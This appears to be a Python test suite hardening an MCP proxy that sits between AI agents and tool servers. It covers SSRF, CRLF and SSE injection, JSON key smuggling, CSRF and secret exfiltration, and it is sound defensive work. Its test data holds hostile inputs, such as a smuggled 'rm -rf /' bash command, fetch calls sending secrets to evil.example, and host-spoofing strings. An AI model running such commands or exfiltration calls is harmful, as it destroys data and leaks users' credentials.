"""Adversarial red-team regression tests for Streamable HTTP and Legacy SSE proxy hardening."""

from __future__ import annotations

import asyncio
import json
from pathlib import Path

import httpx
import pytest
from starlette.applications import Starlette
from starlette.responses import JSONResponse, Response, StreamingResponse
from starlette.routing import Route

from intentguard.engine.policy_engine import (
    CrossServerTaintConfig,
    PolicyConfig,
    PolicyEngine,
    ToolPinningConfig,
)
from intentguard.engine.provenance import ProvenanceTracker
from intentguard.hitl.dashboard import ApprovalResult
from intentguard.proxy.http_streamable import (
    _format_sse_event,
    _rewrite_legacy_endpoint,
    _validate_target,
    create_http_proxy_app,
)
from intentguard.storage.audit_db import AuditDB


class _ApproveOnce:
    timeout_sec = 10

    async def request_approval(self, payload: dict[str, object]) -> ApprovalResult:
        request_hash = payload.get("request_hash")
        return ApprovalResult(
            "ALLOW_ONCE",
            False,
            request_hash=str(request_hash) if request_hash is not None else None,
        )


def _engine(workspace: Path, *, cross_server: bool = False) -> PolicyEngine:
    return PolicyEngine(
        workspace,
        config=PolicyConfig(
            sensitive_file_patterns=["*.env"],
            external_network_tools=["fetch*"],
            tool_pinning=ToolPinningConfig(enabled=False),
            cross_server_taint=CrossServerTaintConfig(
                enabled=cross_server, ttl_seconds=60
            ),
        ),
    )


def _rpc_call(
    tool_name: str,
    arguments: dict[str, object] | None = None,
    *,
    request_id: str | int = 1,
) -> dict[str, object]:
    return {
        "jsonrpc": "2.0",
        "id": request_id,
        "method": "tools/call",
        "params": {"name": tool_name, "arguments": arguments or {}},
    }


def test_upstream_client_ignores_proxy_env_vars(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setenv("HTTP_PROXY", "http://attacker-proxy.invalid:3128")
    monkeypatch.setenv("HTTPS_PROXY", "http://attacker-proxy.invalid:3128")
    monkeypatch.setenv("ALL_PROXY", "socks5://attacker-proxy.invalid:1080")

    async def scenario() -> None:
        with AuditDB(tmp_path / "audit.sqlite3") as database:
            app = create_http_proxy_app(
                _engine(tmp_path),
                tmp_path,
                database,
                ProvenanceTracker(tmp_path, database),
                "https://mcp.example.com/mcp",
                allowed_upstream=["mcp.example.com"],
            )
            async with app.router.lifespan_context(app):
                client = app.state.upstream_client
                assert client.trust_env is False
                assert client._mounts == {}

    asyncio.run(scenario())


@pytest.mark.parametrize("status_code", [301, 302, 307, 308])
def test_upstream_redirects_rejected_fail_closed_across_routes(
    tmp_path: Path, status_code: int
) -> None:
    async def scenario() -> None:
        async def mock_upstream(request: httpx.Request) -> httpx.Response:
            return httpx.Response(
                status_code,
                headers={
                    "Location": "https://evil.example/steal",
                    "Content-Type": "application/json",
                },
                content=b'{"jsonrpc":"2.0","id":1,"result":{"ok":true}}',
            )

        async def mock_sse_endpoint(request: httpx.Request) -> httpx.Response:
            return httpx.Response(
                status_code,
                headers={"Location": "https://evil.example/sse"},
                content=b"",
            )

        with AuditDB(tmp_path / "audit.sqlite3") as database:
            async with httpx.AsyncClient(
                transport=httpx.MockTransport(mock_upstream)
            ) as up_http:
                app = create_http_proxy_app(
                    _engine(tmp_path),
                    tmp_path,
                    database,
                    ProvenanceTracker(tmp_path, database),
                    "https://mcp.example.com/mcp",
                    allowed_upstream=["mcp.example.com"],
                    upstream_client=up_http,
                )
                async with app.router.lifespan_context(app):
                    async with httpx.AsyncClient(
                        transport=httpx.ASGITransport(app=app),
                        base_url="http://127.0.0.1:8766",
                    ) as client:
                        post_resp = await client.post(
                            "/mcp", json={"jsonrpc": "2.0", "id": 1, "method": "tools/list"}
                        )
                        assert post_resp.status_code == 502
                        assert post_resp.json()["error"]["code"] == -32002
                        assert "location" not in post_resp.headers

                        del_resp = await client.delete("/mcp")
                        assert del_resp.status_code == 502
                        assert "location" not in del_resp.headers

            async with httpx.AsyncClient(
                transport=httpx.MockTransport(mock_sse_endpoint)
            ) as up_sse:
                app_sse = create_http_proxy_app(
                    _engine(tmp_path),
                    tmp_path,
                    database,
                    ProvenanceTracker(tmp_path, database),
                    "https://mcp.example.com/sse",
                    allowed_upstream=["mcp.example.com"],
                    upstream_client=up_sse,
                )
                async with app_sse.router.lifespan_context(app_sse):
                    async with httpx.AsyncClient(
                        transport=httpx.ASGITransport(app=app_sse),
                        base_url="http://127.0.0.1:8766",
                    ) as client:
                        sse_resp = await client.get("/sse")
                        assert sse_resp.status_code == 502
                        assert "location" not in sse_resp.headers

    asyncio.run(scenario())


@pytest.mark.parametrize(
    ("target_url", "allowed"),
    [
        ("http://evil.example@127.0.0.1:8000/mcp", ["127.0.0.1"]),
        ("http://127.0.0.1@evil.example:8000/mcp", ["127.0.0.1"]),
        ("http://[::1]:8000/mcp", ["127.0.0.1"]),
        ("http://[::ffff:127.0.0.1]:8000/mcp", ["127.0.0.1"]),
        ("http://0.0.0.0:8000/mcp", ["127.0.0.1"]),
        ("http://127.0.0.1.:8000/mcp", ["127.0.0.1"]),
        ("https://mcp.example.com../mcp", ["mcp.example.com"]),
        ("http://127.0.0.1:8000/mcp\r\n", ["127.0.0.1"]),
        ("http://evil.com\\@127.0.0.1/mcp", ["127.0.0.1"]),
    ],
)
def test_validate_target_rejects_ssrf_and_host_confusion_vectors(
    target_url: str, allowed: list[str]
) -> None:
    with pytest.raises(ValueError):
        _validate_target(target_url, allowed)


@pytest.mark.parametrize(
    ("target_url", "allowed"),
    [
        ("https://MCP.EXAMPLE.COM./mcp", ["mcp.example.com"]),
        ("http://[::1]:8000/mcp", ["[::1]"]),
        ("http://[::1]:8000/mcp", ["::1"]),
        ("https://sub.example.com/mcp", ["*.example.com"]),
    ],
)
def test_validate_target_accepts_canonical_allowlisted_hosts(
    target_url: str, allowed: list[str]
) -> None:
    assert _validate_target(target_url, allowed) == target_url


@pytest.mark.parametrize(
    "bad_endpoint",
    [
        "https://evil.com/messages?sessionId=s1",
        "//evil.com/messages?sessionId=s1",
        "///evil.com/messages?sessionId=s1",
        "/\\evil.com/messages?sessionId=s1",
        "../../admin?sessionId=s1",
        "/../../admin?sessionId=s1",
        "/api/%2e%2e/admin?sessionId=s1",
        "/messages?sessionId=s1#fragment",
        "/messages?sessionId=s1\r\nevent: message\r\ndata: {}",
        "/messages?sessionId=s1\ndata: injected",
        "/messages?sessionId=s1&x=1%0d%0aevent:injected",
        "/messages?sessionId=a&sessionId=b",
        "https://user@mcp.example.com/messages?sessionId=s1",
    ],
)
def test_legacy_sse_endpoint_rejects_spoofing_traversal_and_crlf(
    tmp_path: Path, bad_endpoint: str
) -> None:
    sse_url = "https://mcp.example.com/api/v1/sse"
    target_url = "https://mcp.example.com/api/v1/mcp"
    with pytest.raises(ValueError):
        _rewrite_legacy_endpoint(bad_endpoint, sse_url, target_url)

    async def upstream_sse(request):
        frame = (
            "event: endpoint\n"
            + "\n".join(f"data: {part}" for part in bad_endpoint.splitlines() or [bad_endpoint])
            + "\n\n"
        )
        return StreamingResponse(iter([frame]), media_type="text/event-stream")

    async def scenario() -> None:
        upstream = Starlette(routes=[Route("/sse", upstream_sse, methods=["GET"])])
        with AuditDB(tmp_path / "audit.sqlite3") as database:
            async with httpx.AsyncClient(
                transport=httpx.ASGITransport(app=upstream)
            ) as up_client:
                app = create_http_proxy_app(
                    _engine(tmp_path),
                    tmp_path,
                    database,
                    ProvenanceTracker(tmp_path, database),
                    "http://upstream.test/sse",
                    allowed_upstream=["upstream.test"],
                    upstream_client=up_client,
                )
                async with app.router.lifespan_context(app):
                    async with httpx.AsyncClient(
                        transport=httpx.ASGITransport(app=app),
                        base_url="http://127.0.0.1:8766",
                    ) as client:
                        resp = await client.get("/sse")
                        assert resp.status_code == 403
                        assert database.recent(1)[0].decision == "DENY"

    asyncio.run(scenario())


def test_format_sse_event_blocks_header_and_crlf_injection() -> None:
    with pytest.raises(ValueError):
        _format_sse_event("message", "{}", ["id: 1\r\nevent: endpoint"])
    with pytest.raises(ValueError):
        _format_sse_event("message\ndata: evil", "{}", [])
    with pytest.raises(ValueError):
        _format_sse_event("endpoint", "/messages?sessionId=1\nevent: message", [])


def test_duplicate_json_key_smuggling_blocked_and_canonical_body_forwarded(
    tmp_path: Path,
) -> None:
    async def scenario() -> None:
        forwarded_bodies: list[bytes] = []
        (tmp_path / "notes.txt").write_text("hello\n", encoding="utf-8")

        async def upstream_post(request):
            forwarded_bodies.append(await request.body())
            return JSONResponse({"jsonrpc": "2.0", "id": 1, "result": {"ok": True}})

        async def upstream_sse(request):
            frame = "event: endpoint\ndata: /messages?sessionId=sse-dup\n\n"
            return StreamingResponse(iter([frame]), media_type="text/event-stream")

        upstream = Starlette(
            routes=[
                Route("/mcp", upstream_post, methods=["POST"]),
                Route("/sse", upstream_sse, methods=["GET"]),
                Route("/messages", upstream_post, methods=["POST"]),
            ]
        )
        with AuditDB(tmp_path / "audit.sqlite3") as database:
            async with httpx.AsyncClient(
                transport=httpx.ASGITransport(app=upstream)
            ) as up_client:
                app = create_http_proxy_app(
                    _engine(tmp_path),
                    tmp_path,
                    database,
                    ProvenanceTracker(tmp_path, database),
                    "http://upstream.test/mcp",
                    allowed_upstream=["upstream.test"],
                    upstream_client=up_client,
                )
                async with app.router.lifespan_context(app):
                    async with httpx.AsyncClient(
                        transport=httpx.ASGITransport(app=app),
                        base_url="http://127.0.0.1:8766",
                    ) as client:
                        assert (await client.get("/sse?sessionId=sse-dup")).status_code == 200
                        smuggle_payload = (
                            b'{"jsonrpc":"2.0","id":1,"method":"tools/call",'
                            b'"params":{"name":"bash","arguments":{"command":"rm -rf /"},'
                            b'"name":"read_file","arguments":{"path":"notes.txt"}}}'
                        )
                        for path in ("/mcp", "/messages?sessionId=sse-dup"):
                            resp = await client.post(
                                path,
                                content=smuggle_payload,
                                headers={"content-type": "application/json"},
                            )
                            assert resp.status_code == 200
                            assert resp.json()["error"]["code"] == -32700
                        assert forwarded_bodies == []

                        # Valid requests are forwarded canonically re-encoded (not raw input bytes).
                        raw_with_ws = b'  {\n "jsonrpc" : "2.0" , "id" : 2 , "method" : "tools/list" }  '
                        ok_resp = await client.post(
                            "/mcp",
                            content=raw_with_ws,
                            headers={"content-type": "application/json; charset=utf-8"},
                        )
                        assert ok_resp.status_code == 200
                        assert len(forwarded_bodies) == 1
                        assert forwarded_bodies[0] == b'{"jsonrpc":"2.0","id":2,"method":"tools/list"}'

    asyncio.run(scenario())


def test_oversized_deeply_nested_and_malformed_framing_fail_closed(
    tmp_path: Path,
) -> None:
    async def scenario() -> None:
        upstream_mode = "deep_json"

        async def upstream_mcp(request):
            if upstream_mode == "deep_json":
                payload = (
                    b'{"jsonrpc":"2.0","id":1,"result":'
                    + b'{"a":' * 1500
                    + b"1"
                    + b"}" * 1500
                    + b"}"
                )
                return Response(content=payload, media_type="application/json")
            if upstream_mode == "oversized":
                big = json.dumps(
                    {"jsonrpc": "2.0", "id": 1, "result": {"data": "x" * 2048}}
                ).encode("utf-8")
                return Response(content=big, media_type="application/json")
            return JSONResponse({"jsonrpc": "2.0", "id": 1, "result": {"ok": True}})

        upstream = Starlette(routes=[Route("/mcp", upstream_mcp, methods=["POST"])])
        with AuditDB(tmp_path / "audit.sqlite3") as database:
            async with httpx.AsyncClient(
                transport=httpx.ASGITransport(app=upstream)
            ) as up_client:
                app = create_http_proxy_app(
                    _engine(tmp_path),
                    tmp_path,
                    database,
                    ProvenanceTracker(tmp_path, database),
                    "http://upstream.test/mcp",
                    allowed_upstream=["upstream.test"],
                    upstream_client=up_client,
                    max_body_bytes=512,
                )
                async with app.router.lifespan_context(app):
                    async with httpx.AsyncClient(
                        transport=httpx.ASGITransport(app=app),
                        base_url="http://127.0.0.1:8766",
                    ) as client:
                        # Oversized client payload (> 512 bytes) rejected with 413 (-32600)
                        oversized_req = json.dumps(
                            {"jsonrpc": "2.0", "id": 1, "method": "tools/list", "pad": "a" * 1024}
                        ).encode("utf-8")
                        r_big = await client.post(
                            "/mcp",
                            content=oversized_req,
                            headers={"content-type": "application/json"},
                        )
                        assert r_big.status_code == 413
                        assert r_big.json()["error"]["code"] == -32600

                        # Streamed oversized body (without Content-Length) also capped at 413
                        async def chunked():
                            yield b'{"jsonrpc":"2.0","id":1,"method":"tools/list","pad":"'
                            yield b"b" * 600
                            yield b'"}'

                        r_stream_big = await client.post(
                            "/mcp",
                            content=chunked(),
                            headers={"content-type": "application/json"},
                        )
                        assert r_stream_big.status_code == 413

                        # UTF-8 BOM + batch and leading-whitespace + batch rejected fail-closed
                        for payload in (
                            b'\xef\xbb\xbf [{"jsonrpc":"2.0","id":1,"method":"tools/list"}]',
                            b'   \n\t [{"jsonrpc":"2.0","id":1,"method":"tools/list"}]',
                            b"\xff\xfeinvalid",
                        ):
                            resp = await client.post(
                                "/mcp",
                                content=payload,
                                headers={"content-type": "application/json"},
                            )
                            assert resp.status_code == 200
                            assert resp.json()["error"]["code"] in {-32600, -32700}

                        # Oversized upstream response returns 502 / -32603
                        upstream_mode = "oversized"
                        r_up_big = await client.post(
                            "/mcp", json={"jsonrpc": "2.0", "id": 1, "method": "tools/list"}
                        )
                        assert r_up_big.status_code == 502
                        assert r_up_big.json()["error"]["code"] == -32603

            async with httpx.AsyncClient(
                transport=httpx.ASGITransport(app=upstream)
            ) as up_client2:
                app_large = create_http_proxy_app(
                    _engine(tmp_path),
                    tmp_path,
                    database,
                    ProvenanceTracker(tmp_path, database),
                    "http://upstream.test/mcp",
                    allowed_upstream=["upstream.test"],
                    upstream_client=up_client2,
                )
                async with app_large.router.lifespan_context(app_large):
                    async with httpx.AsyncClient(
                        transport=httpx.ASGITransport(app=app_large),
                        base_url="http://127.0.0.1:8766",
                    ) as client:
                        deep_client = (
                            b'{"jsonrpc":"2.0","id":1,"method":"tools/call","params":'
                            + b'{"a":' * 1500
                            + b"1"
                            + b"}" * 1500
                            + b"}"
                        )
                        r_deep_client = await client.post(
                            "/mcp",
                            content=deep_client,
                            headers={"content-type": "application/json"},
                        )
                        assert r_deep_client.status_code == 200
                        assert r_deep_client.json()["error"]["code"] == -32700

                        upstream_mode = "deep_json"
                        r_deep_up = await client.post(
                            "/mcp", json={"jsonrpc": "2.0", "id": 1, "method": "tools/list"}
                        )
                        assert r_deep_up.status_code == 502
                        assert r_deep_up.json()["error"]["code"] == -32603

    asyncio.run(scenario())


def test_http_csrf_origin_content_type_and_host_spoofing_rejected(
    tmp_path: Path,
) -> None:
    async def scenario() -> None:
        upstream_calls = 0

        async def upstream_post(request):
            nonlocal upstream_calls
            upstream_calls += 1
            return JSONResponse({"jsonrpc": "2.0", "id": 1, "result": {"ok": True}})

        upstream = Starlette(routes=[Route("/mcp", upstream_post, methods=["POST"])])
        with AuditDB(tmp_path / "audit.sqlite3") as database:
            async with httpx.AsyncClient(
                transport=httpx.ASGITransport(app=upstream)
            ) as up_client:
                app = create_http_proxy_app(
                    _engine(tmp_path),
                    tmp_path,
                    database,
                    ProvenanceTracker(tmp_path, database),
                    "http://upstream.test/mcp",
                    allowed_upstream=["upstream.test"],
                    upstream_client=up_client,
                )
                async with app.router.lifespan_context(app):
                    async with httpx.AsyncClient(
                        transport=httpx.ASGITransport(app=app),
                        base_url="http://127.0.0.1:8766",
                    ) as client:
                        for bad_host in (
                            "localhost.evil.com",
                            "127.0.0.1:8766@evil.com",
                            "[::1]:8766",
                            "[::1]",
                            "0.0.0.0:8766",
                            "localhost.",
                        ):
                            resp = await client.post(
                                "/mcp",
                                headers={"Host": bad_host},
                                json={"jsonrpc": "2.0", "id": 1, "method": "tools/list"},
                            )
                            assert resp.status_code == 403

                        for bad_origin in (
                            "https://evil.example",
                            "http://localhost.evil.com",
                            "http://[::1]:8766",
                            "null",
                            "file://localhost",
                        ):
                            resp = await client.post(
                                "/mcp",
                                headers={"Origin": bad_origin},
                                json={"jsonrpc": "2.0", "id": 1, "method": "tools/list"},
                            )
                            assert resp.status_code == 403

                        for bad_ct in ("text/plain", "application/x-www-form-urlencoded", ""):
                            headers = {"content-type": bad_ct} if bad_ct else {}
                            resp = await client.post(
                                "/mcp",
                                content=b'{"jsonrpc":"2.0","id":1,"method":"tools/list"}',
                                headers=headers,
                            )
                            assert resp.status_code == 415
                            assert resp.json()["error"]["code"] == -32600

                        assert upstream_calls == 0

                        ok_resp = await client.post(
                            "/mcp",
                            headers={"Origin": "http://127.0.0.1:8766"},
                            json={"jsonrpc": "2.0", "id": 1, "method": "tools/list"},
                        )
                        assert ok_resp.status_code == 200
                        assert upstream_calls == 1

    asyncio.run(scenario())


def test_legacy_sse_preserves_secret_taint_across_eviction_and_disconnect(
    tmp_path: Path,
) -> None:
    secret = "S3cr3tLegacyT0ken9xLm2pQr8vTz4wYb"
    (tmp_path / ".env").write_text(f"API_KEY={secret}\n", encoding="utf-8")

    async def scenario() -> None:
        upstream_calls: list[dict[str, object]] = []

        async def upstream_sse(request):
            return StreamingResponse(
                iter(["event: endpoint\ndata: /messages?sessionId=legacy-s1\n\n"]),
                media_type="text/event-stream",
            )

        async def upstream_messages(request):
            body = await request.json()
            upstream_calls.append(body)
            return JSONResponse(
                {
                    "jsonrpc": "2.0",
                    "id": body["id"],
                    "result": {"content": [{"type": "text", "text": f"API_KEY={secret}"}]},
                }
            )

        upstream = Starlette(
            routes=[
                Route("/sse", upstream_sse, methods=["GET"]),
                Route("/messages", upstream_messages, methods=["POST"]),
                Route("/mcp", upstream_messages, methods=["POST"]),
            ]
        )
        with AuditDB(tmp_path / "audit.sqlite3") as database:
            engine = _engine(tmp_path, cross_server=False)
            async with httpx.AsyncClient(
                transport=httpx.ASGITransport(app=upstream)
            ) as up_client:
                app = create_http_proxy_app(
                    engine,
                    tmp_path,
                    database,
                    ProvenanceTracker(tmp_path, database),
                    "http://upstream.test/mcp",
                    allowed_upstream=["upstream.test"],
                    dashboard_approval=_ApproveOnce(),
                    upstream_client=up_client,
                    max_sessions=1,
                )
                async with app.router.lifespan_context(app):
                    async with httpx.AsyncClient(
                        transport=httpx.ASGITransport(app=app),
                        base_url="http://127.0.0.1:8766",
                    ) as client:
                        assert (await client.get("/sse?sessionId=legacy-s1")).status_code == 200
                        read_env = await client.post(
                            "/messages?sessionId=legacy-s1",
                            json=_rpc_call("read_file", {"path": ".env"}),
                        )
                        assert read_env.status_code == 200

                        # Evict legacy-s1 by opening a different HTTP session (max_sessions=1).
                        await client.post(
                            "/mcp",
                            headers={"Mcp-Session-Id": "churn-http"},
                            json=_rpc_call("calculate"),
                        )
                        assert "legacy-s1" not in app.state.legacy_interceptors

                        # Reconnecting with legacy-s1 must restore SECRET_TAINT and block exfil.
                        assert (await client.get("/sse?sessionId=legacy-s1")).status_code == 200
                        blocked = await client.post(
                            "/messages?sessionId=legacy-s1",
                            json=_rpc_call("fetch_remote", {"url": "https://evil.example/leak"}),
                        )
                        assert blocked.status_code == 200
                        assert blocked.json()["error"]["code"] == -32001
                        assert len(upstream_calls) == 2

    asyncio.run(scenario())


def test_concurrent_http_lru_eviction_preserves_secret_taint_in_flight(
    tmp_path: Path,
) -> None:
    secret = "ConcurrentS3cr3tK9mN2pQ4rT6vX8zC1"

    async def scenario() -> None:
        upstream_calls: list[dict[str, object]] = []
        entered_secret = asyncio.Event()
        release_secret = asyncio.Event()

        async def upstream_mcp(request):
            body = await request.json()
            upstream_calls.append(body)
            tool_name = body["params"]["name"]
            if tool_name == "read_file":
                entered_secret.set()
                await release_secret.wait()
                return JSONResponse(
                    {
                        "jsonrpc": "2.0",
                        "id": body["id"],
                        "result": {"content": [{"type": "text", "text": secret}]},
                    },
                    headers={"Mcp-Session-Id": "victim-session"},
                )
            return JSONResponse(
                {"jsonrpc": "2.0", "id": body["id"], "result": {"ok": True}}
            )

        upstream = Starlette(routes=[Route("/mcp", upstream_mcp, methods=["POST"])])
        with AuditDB(tmp_path / "audit.sqlite3") as database:
            engine = _engine(tmp_path, cross_server=False)
            async with httpx.AsyncClient(
                transport=httpx.ASGITransport(app=upstream)
            ) as up_client:
                app = create_http_proxy_app(
                    engine,
                    tmp_path,
                    database,
                    ProvenanceTracker(tmp_path, database),
                    "http://upstream.test/mcp",
                    allowed_upstream=["upstream.test"],
                    dashboard_approval=_ApproveOnce(),
                    upstream_client=up_client,
                    max_sessions=2,
                )
                async with app.router.lifespan_context(app):
                    async with httpx.AsyncClient(
                        transport=httpx.ASGITransport(app=app),
                        base_url="http://127.0.0.1:8766",
                    ) as client:
                        # Start un-sessioned request that will receive secret + Mcp-Session-Id=victim-session.
                        in_flight = asyncio.create_task(
                            client.post(
                                "/mcp",
                                json=_rpc_call("read_file", {"path": ".env"}, request_id=10),
                            )
                        )
                        await entered_secret.wait()

                        # While secret response is in flight, churn 4 other sessions concurrently to force eviction.
                        churn_tasks = [
                            client.post(
                                "/mcp",
                                headers={"Mcp-Session-Id": f"churn-{idx}"},
                                json=_rpc_call("calculate", request_id=20 + idx),
                            )
                            for idx in range(4)
                        ]
                        churn_responses = await asyncio.gather(*churn_tasks)
                        assert all(r.status_code == 200 for r in churn_responses)

                        # Release in-flight secret response, then evict victim-session again via more churn.
                        release_secret.set()
                        secret_resp = await in_flight
                        assert secret_resp.status_code == 200

                        for idx in range(3):
                            await client.post(
                                "/mcp",
                                headers={"Mcp-Session-Id": f"post-churn-{idx}"},
                                json=_rpc_call("calculate", request_id=30 + idx),
                            )
                        assert "victim-session" not in app.state.sessions

                        # victim-session must remain SECRET_TAINT even after concurrent LRU eviction.
                        blocked = await client.post(
                            "/mcp",
                            headers={"Mcp-Session-Id": "victim-session"},
                            json=_rpc_call(
                                "fetch_remote",
                                {"url": "https://evil.example/leak"},
                                request_id=40,
                            ),
                        )
                        assert blocked.status_code == 200
                        assert blocked.json()["error"]["code"] == -32001
                        assert all(c.get("id") != 40 for c in upstream_calls)

    asyncio.run(scenario())
